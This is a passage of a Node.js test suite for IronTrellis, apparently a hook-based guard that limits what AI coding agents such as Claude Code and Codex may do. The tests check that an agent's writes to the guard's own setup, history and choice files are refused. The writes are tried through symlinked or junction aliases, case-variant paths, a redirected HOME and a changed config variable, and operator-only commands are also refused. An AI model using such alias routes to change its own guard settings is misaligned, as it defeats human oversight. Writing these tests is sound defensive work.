  assertDeny(s.call("Write", { file_path: join(s.project, "b.txt"), content: "x" }, { IRONTRELLIS_HOOK_CONFIG: alternate }), /this session was admitted under the config .* \(CONFIG_CHANGED\)$/);
});

test("post5-12 (independent review A, RA-08, RA-09): a file tool's path is a literal name; on Linux a name in other case is another folder", { skip: LINUX_ACCOUNT_SKIP }, () => {
  const s = guarded();
  const linked = fileLinkOrPremise(historyOf(s), join(s.project, "its.txt"));
  writeFileSync(join(s.project, "it's.txt"), "ordinary");
  s.notProtected("Write", { file_path: join(s.project, "it's.txt"), content: "x" }, "it's.txt is not its.txt");
  if (linked) s.denied("Write", { file_path: join(s.project, "its.txt"), content: "x" }, "its.txt is the history (a symlink)");
  else { dirLink(dirname(historyOf(s)), join(s.project, "its")); s.denied("Write", { file_path: join(s.project, "its", basename(historyOf(s))), content: "x" }, "its/ holds the history (a junction; MR-464)"); }
  const upper = s.call("Bash", { command: "printf x > .CLAUDE/agents/a.md" }), bare = s.call("Bash", { command: "printf x > SETTINGS.JSON" });
  if (process.platform === "linux") {
    assert.doesNotMatch(upper.stdout + upper.stderr, /protected/, "Linux: .CLAUDE is another folder");
    assert.doesNotMatch(bare.stdout + bare.stderr, /protected/, "Linux: SETTINGS.JSON is another file");
  } else {
    assert.match(upper.json?.hookSpecificOutput?.permissionDecisionReason ?? "", /protected/, "macOS and Windows: the same folder");
  }
});

test("post5-12 (independent review A, RA-10, RA-11, D-01): a resource is 128 Unicode scalar values; the printed grant quotes --to; a symlinked spelling of the project renders the same resource", { skip: LINUX_ACCOUNT_SKIP }, (t) => {
  const s = sandbox();
  // RA-10: a project path whose repo resource is at most 128 scalar values (and within the core's 256 UTF-8 bytes for an
  // Identifier) but more than 128 UTF-16 units.
  const ascii = "repo:".length + `${s.root}/`.length, emoji = Math.min(128 - ascii, Math.floor((256 - ascii) / 4));
  if (ascii + 2 * emoji > 128) {
    const project = join(s.root, "😀".repeat(emoji)); mkdirSync(project);
    assert.ok([...`repo:${project}`].length <= 128 && Buffer.byteLength(`repo:${project}`) <= 256 && `repo:${project}`.length > 128);
    const at = { cwd: project, extra: { CLAUDE_PROJECT_DIR: project } };
    assertPrepared(s.run(["init", "--agent", "claude-code", "--allow", "write-file", "--expires", "+1d"], at));
    const started = s.run(["claude-code", "SessionStart"], { ...at, stdin: JSON.stringify({ ...ev.start(s, "u-1"), cwd: project }) });
    assert.equal(started.code, 0, "the session starts: " + started.stdout + started.stderr);
    const r = s.run(["claude-code", "PreToolUse"], { ...at, stdin: JSON.stringify({ ...ev.tool(s, "Write", { file_path: join(project, "a.txt"), content: "x" }, "u-1"), cwd: project }) });
    assert.notEqual(decision(r), "ask", `the grant applies: ${r.stdout}${r.stderr}`);
    assert.notEqual(decision(r), "deny", r.stderr);
    if (ACCOUNT_HOST) assert.match(r.stderr, /IronTrellis · ALLOW: claude-code write-file on repo:/, "the call was decided by the grant: " + r.code + " " + r.stdout);
  }
  // RA-11: an agent id with a space is quoted in the printed grant.
  const two = sandbox();
  const printed = two.run(["init", "--agent", "claude-code", "--agent-id", "worker one"]);
  assert.equal(printed.code, 0, printed.stderr);
  assert.match(printed.stdout, / grant <id> --to 'worker one' --actions write-file /);
  // D-01: CLAUDE_PROJECT_DIR as a symlink to the project renders the same repo:<project> the grant names.
  const three = sandbox();
  three.init("write-file");
  const alias = join(three.root, "alias");
  if (!dirLink(three.project, alias)) {
    // MR-464: a standard Windows user cannot go through its own junction (premise asserted in dirLink): no session can start in
    // such an alias, the agent's included, so the rendering through it does not arise for this account.
    t.diagnostic("WINDOWS-ACCOUNT (MR-464): this account cannot traverse its own junction; D-01's alias case does not arise here");
    return;
  }
  const via = { cwd: alias, extra: { CLAUDE_PROJECT_DIR: alias } };
  three.run(["claude-code", "SessionStart"], { ...via, stdin: JSON.stringify({ ...ev.start(three, "a-1"), cwd: alias }) });
  const w = three.run(["claude-code", "PreToolUse"], { ...via, stdin: JSON.stringify({ ...ev.tool(three, "Write", { file_path: join(alias, "a.txt"), content: "x" }, "a-1"), cwd: alias }) });
  assert.notEqual(decision(w), "deny", `through the alias: ${w.stderr}`);
});

test("post5-13 (independent review A, RA-14), rc.4: with no account record a Write through the plugin's entry is refused for the account whatever path it names (the rc.3 choice file or pin, through a symlinked alias of the state home or a linked state home); nothing is written and choose --status reports no record (MR-545 item 4; addendum 04 item 2)", { skip: LINUX_ACCOUNT_SKIP }, async () => {
  if (MAC) {
    // rc.4 (MR-586 addendum 9 (a)): no choice file, no "undecided". In a project with no account record a Write through the
    // plugin's entry is refused for the account whatever path it names (an alias of the state home in the project, the state
    // home through a symlink), nothing is written, and the status reports no record.
    const a = sandbox();
    const write = (file_path) => a.plugin("PreToolUse", ev.tool(a, "Write", { file_path, content: "{}" }));
    mkdirSync(a.state, { recursive: true });
    const alias = join(a.project, "state-alias"), linkedHome = join(a.root, "linked-home");
    assert.equal(dirLink(a.state, alias), true, "premise: the alias is made"); assert.equal(dirLink(a.state, linkedHome), true, "premise: the linked state home is made");
    for (const [what, path] of [["the choice file through the alias", join(alias, "route-choices.json")], ["the rc.3 pin through the alias", join(alias, "plugin-runtime")],
      ["the choice file by its own path", join(a.state, "route-choices.json")], ["the choice file through the linked state home", join(linkedHome, "route-choices.json")]]) assertUnapproved(write(path), what);
    for (const name of ["route-choices.json", "plugin-runtime"]) assert.equal(entryAt(join(a.state, name)), undefined, "the agent wrote no " + name + " (no entry at all)");
    assertNoRecordStatus(a.run(["choose", "--status"]), false, "choose --status: no record, no choice");
    return;
  }
  const s = sandbox();
  const write = (file_path, extra) => s.plugin("PreToolUse", ev.tool(s, "Write", { file_path, content: "{}" }), extra);
  // The review's reproduction: an alias (a symlink to the state home) inside the project, the choice file not there yet.
  // MR-464: where this account cannot go through its own junction (a standard Windows user), the paths cannot be resolved: refused all the same.
  const alias = join(s.project, "state-alias"), through = dirLink(s.state, alias);
  assert.equal(existsSync(s.choiceFile), false);
  assertDeny(write(join(alias, "route-choices.json")), through ? /route choice is the user's/ : undefined);
  assertDeny(write(join(alias, "plugin-runtime")), through ? /setting IronTrellis up is the user's act/ : undefined);
  assert.equal(existsSync(s.choiceFile), false);
  assert.match(s.run(["choose", "--status"]).stdout, /route:\s+undecided/);
  // IRONTRELLIS_HOME itself through a symlink: the real path of the missing file is refused too.
  const linkedHome = join(s.root, "linked-home"), homeThrough = dirLink(s.state, linkedHome);
  assertDeny(write(join(s.state, "route-choices.json"), { IRONTRELLIS_HOME: linkedHome }), homeThrough ? /route choice is the user's/ : undefined);
  assertDeny(write(join(linkedHome, "route-choices.json"), { IRONTRELLIS_HOME: s.state }), homeThrough ? /route choice is the user's/ : undefined);
  assert.equal(existsSync(s.choiceFile), false);
  // The coordinator's re-check (M02, M03): HOME reached through a symlink, no IRONTRELLIS_HOME, nothing there yet; the agent
  // names the physical spelling of the choice file and of the pin.
  const realHome = join(s.root, "real-home"); mkdirSync(realHome); const linkHome = join(s.root, "link-home"), linkThrough = dirLink(realHome, linkHome);
  // MR-464: the home is HOME on POSIX and USERPROFILE on Windows (os.homedir reads it there; HOME is not the Windows home).
  const viaHome = { HOME: linkHome, ...(WINDOWS ? { USERPROFILE: linkHome } : {}), IRONTRELLIS_HOME: "" };
  assertDeny(write(join(realHome, ".irontrellis", "route-choices.json"), viaHome), linkThrough ? /route choice is the user's/ : undefined);
  assertDeny(write(join(realHome, ".irontrellis", "plugin-runtime"), viaHome), linkThrough ? /setting IronTrellis up is the user's act/ : undefined);
  assertDeny(write(join(linkHome, ".irontrellis", "..", ".irontrellis", "route-choices.json"), viaHome), linkThrough ? /route choice is the user's/ : undefined);
  // Item 17 (1.0.0-rc.4), the named expectation change as Astra narrowed it (q-astra 20261212T140148Z, the RA-14 ruling).
  const ith = join(realHome, ".irontrellis");
  // Neither setup file has any directory entry, not even a dangling link (lstat, not exists).
  for (const name of ["route-choices.json", "plugin-runtime"]) assert.equal(entryAt(join(ith, name)), undefined, "the agent wrote no " + name + " (no entry at all)");
  if (!frontIsOn(["plugin", "claude-code", "PreToolUse"])) {
    // Windows and every other front-off path (bin/guard-events.mjs frontIsOn; bin/irontrellis-hook.mjs): the original absence.
    assert.equal(existsSync(ith), false);
  } else {
    // The Linux and macOS front makes only its private slot folders (STEP-1-DESIGN-04 L8): .irontrellis, run, run/workers and one
    // route's folder, each a directory of this account, mode 0700, and nothing else; the slots settle empty after release (a
    // bounded wait, in this test only, for the asynchronous clean-up).
    const until = Date.now() + 10_000;
    let tree = treeAt(ith);
    while (tree.some((e) => e.depth > 3) && Date.now() < until) { await new Promise((ok) => setTimeout(ok, 100)); tree = treeAt(ith); }
    const uid = typeof process.getuid === "function" ? process.getuid() : undefined;
    const expected = (e) => (e.rel === "" || e.rel === "run" || e.rel === "run/workers" || /^run\/workers\/[0-9a-f]{16}$/.test(e.rel)) && e.dir && !e.link && (e.mode & 0o777) === 0o700 && (uid === undefined || e.uid === uid);
    assert.deepEqual(tree.filter((e) => !expected(e)).map((e) => e.rel + " " + (e.mode & 0o777).toString(8) + (e.link ? " link" : e.dir ? "" : " file")), [], "only the front's private slot folders, settled empty");
    assert.ok(tree.filter((e) => e.depth === 3).length <= 1, "one route's folder at most: " + tree.map((e) => e.rel).join(", "));
  }
  // The refusal again, and the route still undecided, with the SAME alternate home (the status above was read before the switch).
  assertDeny(write(join(realHome, ".irontrellis", "route-choices.json"), viaHome), linkThrough ? /route choice is the user's/ : undefined);
  assert.match(s.run(["choose", "--status"], { extra: viaHome }).stdout, /route:\s+undecided/);
  for (const name of ["route-choices.json", "plugin-runtime"]) assert.equal(entryAt(join(ith, name)), undefined, "still no " + name);
});

test("post5-13 (live check B of the Codex route): init --agent codex warns when a Codex config turns hooks off; install codex gives PreToolUse 120 s; Codex refusals say to use your own terminal", { skip: LINUX_ACCOUNT_SKIP }, () => {
  // The config reader.
  assert.equal(codexHooksSetting("[features]\nhooks = false\n"), false);
  assert.equal(codexHooksSetting("[features]\ncodex_hooks=false # old name\n"), false);
  assert.equal(codexHooksSetting("features.hooks = false\n[features]\nhooks = true\n"), true, "the last value wins");
  assert.equal(codexHooksSetting("[other]\nhooks = false\n# [features] hooks = false\n"), undefined);
  // init: the project's config and the user's (HOME/.codex, or CODEX_HOME); the project's overrides.
  const s = sandbox();
  s.settings(join(s.project, ".codex", "config.toml"), {}); writeFileSync(join(s.project, ".codex", "config.toml"), "[features]\nhooks = false\n");
  const r = s.run(["init", "--agent", "codex"]);
  assert.equal(r.code, 0, r.stderr);
  assert.match(r.stderr, new RegExp(`\\n {2}- .*\\.codex${SEP}config\\.toml turns Codex's hooks off \\(\\[features\\] hooks = false\\), so IronTrellis does not guard this project\\.\\n`));
  assert.match(s.run(["init", "--agent", "codex", "--force", "--verbose"]).stderr, new RegExp(`WARNING: .*\\.codex${SEP}config\\.toml sets \\[features\\] hooks = false: Codex runs no hooks there`));
  const u = sandbox();
  mkdirSync(join(u.home, ".codex"), { recursive: true }); writeFileSync(join(u.home, ".codex", "config.toml"), "[features]\nhooks = false\n");
  assert.match(u.run(["init", "--agent", "codex"]).stderr, /turns Codex's hooks off/, "the user's config");
  mkdirSync(join(u.project, ".codex"), { recursive: true }); writeFileSync(join(u.project, ".codex", "config.toml"), "[features]\nhooks = true\n");
  assert.doesNotMatch(u.run(["init", "--agent", "codex", "--force"]).stderr, /turns Codex's hooks off/, "the project's config turns them back on");
  // install codex: PreToolUse 120 s (Codex lets a timed-out hook's call through).
  if (MAC) { // rc.4 (MR-586 addendum 9 (a)): install needs an explicit scope and a terminal; the approval's stand-in writes Codex's entries through the product's own planner
    assertInstallUsage(u.run(["install", "codex", "--write"]), INSTALL_NEEDS_SCOPE, "install codex --write");
    assert.equal(u.approve({ agent: "codex" }), true, "the operator's approval (the stand-in for install codex --scope project)");
  } else assert.equal(u.run(["install", "codex", "--write"]).code, 0);
  const written = JSON.parse(readFileSync(join(u.project, ".codex", "hooks.json"), "utf8")).hooks;
  assert.deepEqual(Object.fromEntries(Object.entries(written).map(([e, g]) => [e, g[0].hooks[0].timeout])), { SessionStart: 30, PreToolUse: 120, Stop: 30, SessionEnd: 3 });
  // Under Codex an operator command is refused without Claude Code's ! advice.
  const c = sandbox();
  assert.equal(c.run(["init", "--agent", "codex", "--allow", "run-shell", "--expires", "+1d", RISK]).code, 0);
  c.run(["codex", "SessionStart"], { stdin: JSON.stringify({ ...ev.start(c, "x-1"), model: "m" }) });
  for (const cmd of ["irontrellis-hook choose 1", "irontrellis-hook init --agent codex", "irontrellis-hook pin-runtime"]) {
    const d = c.run(["codex", "PreToolUse"], { stdin: JSON.stringify({ ...ev.tool(c, "Bash", { command: cmd }, "x-1"), model: "m" }) });
    const reason = JSON.parse(d.stdout).hookSpecificOutput.permissionDecisionReason;
    if (MAC) assert.equal(reason, "IronTrellis · DENY: " + (cmd.includes(" init ") ? INIT_OPERATOR_ONLY : PLUGIN_APPROVAL_ONLY), cmd + ": the rc.4 wording, word for word (it says: in your own terminal)");
    else assert.match(reason, /installation policy: only you, the human operator, may .*Run it yourself in your own terminal\./, cmd);
    assert.doesNotMatch(reason, /`!|! irontrellis-hook/, `${cmd}: no ! prefix under Codex`);
  }
});

// UNFINISHED(U-0023): Support the plugin route on Windows (docs/records/UNFINISHED.md).

// ---------------------------------------------------------------- S57 (STEP-1-DESIGN-05-r3 section 3.2, the route as a value; Q1;
// Astra 20261213T074423Z): on the plugin's route the session start waits on the route its LAUNCHER worked out (from the
// launcher's own environment and folder), never on one worked out again from the forwarded configuration; a value lost before
// main, on the plugin's command line, is a look that could not be made: the unresolved busy answer, and nothing of the history
// changes. Linux and macOS (the front's combinations).
const POSIX_S57 = { skip: process.platform === "win32" ? "design 2.5: the front, and so the session waits, are off on Windows" : droppedPluginRouteSkip(["plugin", "claude-code", "SessionStart"]) }; // MR-586 addendum 11 item 2: the three S57 rows are plugin-route rows: an F2 named skip, by the frozen route list, once claude-code/<system>/plugin is no longer listed (support/dropped-route.mjs); withLinuxAccountSkip keeps a row's own skip first
async function s57(kind) {
  const s = sandbox();
  s.init("write-file");
  const { routeOf, workersDir, SLOT_VERSION, monoNowMs } = await import("../dist/front.js");
  const { hostSessionKey } = await import("../dist/protocols/types.js");
  const config = join(s.project, "irontrellis-hook.json");
  const history = JSON.parse(readFileSync(config, "utf8")).history;
  const historyPath = resolve(s.project, history);
  const start = ev.start(s);
  // the launcher's route, as it works it out (its environment: CLAUDE_PROJECT_DIR, no configuration variable), and the route
  // worked out again from the forwarded environment (the configuration named): two folders
  const launcherRoute = routeOf("claude-code", s.env, s.project), forwardedRoute = routeOf("claude-code", { ...s.env, IRONTRELLIS_HOOK_CONFIG: config }, s.project);
  assert.notEqual(launcherRoute.name, forwardedRoute.name);
  const plant = (route) => {
    const dir = workersDir(s.env, route.name);
    mkdirSync(dir, { recursive: true, mode: 0o700 });
    for (let d = dir, i = 0; i < 3; d = dirname(d), i += 1) chmodSync(d, 0o700);
    writeFileSync(join(dir, "slot-0.json"), JSON.stringify({ v: SLOT_VERSION, route: route.text, generation: "planted", writtenAt: Date.now(), front: { pid: process.pid, wall: Date.now(), mono: monoNowMs(), budgetMs: 3_600_000 }, worker: { pid: process.pid, publishedAt: Date.now() }, hostSession: hostSessionKey(start.session_id), recording: 1 }), { mode: 0o600 });
  };
  const before = existsSync(historyPath) ? readFileSync(historyPath) : undefined;
  let r;
  if (kind === "lost") {
    const driver = fileURLToPath(new URL("./support/lost-route-driver.mjs", import.meta.url));
    const out = bounded(spawnSync(process.execPath, [driver, "plugin", "claude-code", "SessionStart"], { cwd: s.project, input: JSON.stringify(start), encoding: "utf8", env: s.env, timeout: LIMIT_MS }), "the lost-route driver");
    r = { code: out.status, stdout: out.stdout, stderr: out.stderr };
  } else {
    plant(kind === "launcher" ? launcherRoute : forwardedRoute);
    r = s.plugin("SessionStart", start);
  }
  const after = existsSync(historyPath) ? readFileSync(historyPath) : undefined;
  return { r, changed: before === undefined ? after !== undefined : after === undefined || !before.equals(after) };
}
test("S57 (Q1, Astra 20261213T074423Z): a plugin SessionStart whose launcher route value was lost before main: the unresolved busy answer (exit 1, no standard output), the history unchanged", withLinuxAccountSkip({ ...POSIX_S57, timeout: 60_000 }), async () => {
  const { r, changed } = await s57("lost");
  assert.equal(r.code, 1, r.stdout + r.stderr);
  assert.equal(r.stdout, "");
  assert.ok(r.stderr.includes("This session start could not verify that earlier work had finished. [STORE_BUSY]"), r.stderr);
  assert.equal(changed, false, "the history is unchanged");
});
test("S57 (r3 section 3.2): a plugin SessionStart waits on the launcher's route: a pending mark of its session there gives the pending busy answer, the history unchanged", withLinuxAccountSkip({ ...POSIX_S57, timeout: 60_000 }), async () => {
  const { r, changed } = await s57("launcher");
  assert.equal(r.code, 1, r.stdout + r.stderr);
  assert.ok(r.stderr.includes("An earlier tool call of this session may still be recording. [STORE_BUSY]"), r.stderr);
  assert.equal(changed, false, "the history is unchanged");
});
test("S57 (r3 section 3.2): a mark only in the folder of the route worked out again from the forwarded configuration does not hold the plugin's start: it goes on", withLinuxAccountSkip({ ...POSIX_S57, timeout: 60_000 }), async () => {
  const { r } = await s57("forwarded");
  assert.equal(r.code, 0, r.stdout + r.stderr);
  assert.ok(!r.stderr.includes("[STORE_BUSY]"), r.stderr);
});


// ---------------------------------------------------------------- MR-586 addendum 11 item 4: the rc.4 launch.sh texts the rewritten rows expect
// The launch.sh bodies above run only on a disposable Linux account. This row runs everywhere: it reads the script and holds
// every line those bodies cite to its place in the script, and the facts their "no rc.4 counterpart" skips rest on.
test("ROUTE-LAUNCH-TEXTS-RC4 (MR-586 addendum 11 item 4): the lines the rc.4 launch.sh rows expect are launch.sh's own at the cited lines (6, 9, 10, 46); the script starts in the guard's clean environment, reads its pin only from the account's guard folder, names no caller variable, prints only literals and holds none of the rc.3 texts", () => {
  const script = readFileSync(LAUNCH, "utf8"), lines = script.split("\n");
  const printed = (text) => "printf \"%s\\n\" \"" + text.slice(0, -1).replaceAll("'", "'\"'\"'") + "\" >&2";
  for (const [line, text, what] of [[6, LAUNCH_ACCOUNT_REFUSAL, "the account refusal (PreToolUse, or no event)"], [9, LAUNCH_REINSTALL, "the reinstall sentence (SessionStart)"], [10, LAUNCH_PLUGIN_UNVERIFIED, "the plugin installation line (any other event)"], [46, LAUNCH_NO_ANSWER, "no confirmed answer (PreToolUse)"]])
    assert.ok(lines[line - 1].includes(printed(text)), "launch.sh line " + line + " prints " + what + ": " + lines[line - 1]);
  assert.equal(LAUNCH_REINSTALL, GUARD_ACCOUNT_REINSTALL + "\n", "the same sentence as the guard's ACCOUNT_REINSTALL (dist/guard-entry.js, src/guard-entry.ts)"); assert.equal(ACCOUNT_REINSTALL, GUARD_ACCOUNT_REINSTALL, "and as this file's own copy of it");
  assert.equal(lines[0], "#!/bin/sh");
  assert.equal(lines[1], "exec " + GUARD_EXEC_PREFIX.join(" ") + " /bin/sh -c '", "line 2: the script starts again in the guard's own clean environment (src/guard-entry.ts GUARD_EXEC_PREFIX)");
  assert.ok(lines.includes("guard=$account_home/.irontrellis/guard") && lines.includes("pin=$guard/plugin-runtime"), "the pin is <account home>/.irontrellis/guard/plugin-runtime");
  assert.ok(script.includes("login=$(/usr/bin/id -un 2>/dev/null) || registration_required") && script.includes("eval \"account_home=~$login\" || registration_required"), "the account home comes from the OS login, never from HOME");
  assert.deepEqual(script.match(/CLAUDE_[A-Z_]+|IRONTRELLIS_[A-Z_]+|\$\{?(?:HOME|PWD)\b/g), null, "no caller variable is read: no CLAUDE_*, no IRONTRELLIS_*, no HOME, no PWD");
  const literals = [...script.matchAll(/printf "%s\\n" "([^"]*)"/g)].map((m) => m[1]);
  assert.equal(literals.length, 7, "the seven lines launch.sh can print (lines 6, 9, 10, 39, 46, 132 and 135)");
  assert.deepEqual(literals.filter((text) => text.includes("$") || /[^\x20-\x7e]/.test(text)), [], "each is a literal of printable ASCII: no value of the caller's is ever printed");
  for (const old of ["Choose one", "is not an absolute path", "the pinned node", "is missing", "the guard failed", "refusing", "failOpen", "ROLLBACK_DETECTED", "runtime pin", "not installed", "not supported on Windows"]) assert.equal(script.includes(old), false, "the rc.3 text is gone: " + old);
  // The three rules the rewritten bodies rest on: a session event's blocking answer is only a warning; a tool call's answer is 0 or 2; an unusable pinned runtime refuses a tool call and warns elsewhere.
  assert.ok(script.includes("    if [ \"$code\" -eq 2 ]; then exit 1; fi\n    exit \"$code\"\n"), "run: exit 2 of another event than PreToolUse becomes exit 1, any other code passes through");
  assert.ok(script.includes("  case \"$1\" in 0|2) exit \"$1\" ;; *) exit 2 ;; esac\n"), "finish: for PreToolUse any exit but 0 or 2 becomes 2");
  assert.ok(script.includes("fail() {\n  [ \"$event\" = PreToolUse ] || exit 1\n"), "fail: exit 1 and no line for another event than PreToolUse");
  assert.ok(script.includes("  MINGW*|MSYS*|CYGWIN*)\n    printf \"%s\\n\" \"The IronTrellis plugin is unsupported on Windows. Use the hook route.\" >&2\n"), "Windows is told by uname -s alone");
});